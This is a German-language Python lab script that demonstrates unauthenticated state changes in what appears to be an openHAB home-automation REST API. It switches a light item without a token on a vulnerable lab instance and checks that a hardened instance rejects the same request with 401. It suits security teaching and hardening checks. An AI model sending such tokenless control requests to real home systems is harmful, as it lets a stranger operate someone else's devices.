"""Szenario A: Unautorisierte Zustandsmanipulation.

Zeigt, dass bei aktiver Implicit User Role ein Item ohne Token ausgelesen und
geschaltet werden kann - und dass das gehaertete System dieselbe Anfrage mit 401
abweist. Rein zu Demonstrationszwecken am eigenen Laborsystem.
"""
import requests

from _lab import banner, bestaetige, cfg

ITEM = "LAB_Licht_Flur"


def zustand(url, item):
    """Liest den Zustand eines Items (ohne Token)."""
    r = requests.get(f"{url}/rest/items/{item}/state", timeout=5)
    return r.text.strip()


def schalte_ohne_token(url, item, befehl):
    """Sendet einen Befehl OHNE Authorization-Kopfzeile. Gibt den HTTP-Code zurueck."""
    r = requests.post(f"{url}/rest/items/{item}",
                      data=befehl, headers={"Content-Type": "text/plain"}, timeout=5)
    return r.status_code


def main():
    banner("Szenario A - Aktor ohne Anmeldung schalten")
    vuln = cfg("OH_URL_VULN", "http://10.42.0.10:8080")
    hard = cfg("OH_URL_HARD", "https://10.42.0.11")
    bestaetige(f"{vuln} (verwundbar) / {hard} (gehaertet)")

    print("\n[verwundbar] Zustand vorher:", zustand(vuln, ITEM))
    code = schalte_ohne_token(vuln, ITEM, "ON")
    print(f"[verwundbar] POST ohne Token -> HTTP {code}")
    print("[verwundbar] Zustand nachher:", zustand(vuln, ITEM))

    print("\n[gehaertet] Gegenprobe: dieselbe Anfrage ohne Token")
    try:
        code = schalte_ohne_token(hard, ITEM, "ON")
        print(f"[gehaertet] POST ohne Token -> HTTP {code} (erwartet: 401)")
    except requests.RequestException as fehler:
        print("[gehaertet] Keine Antwort (z. B. nur ueber Proxy erreichbar):", fehler)


if __name__ == "__main__":
    main()
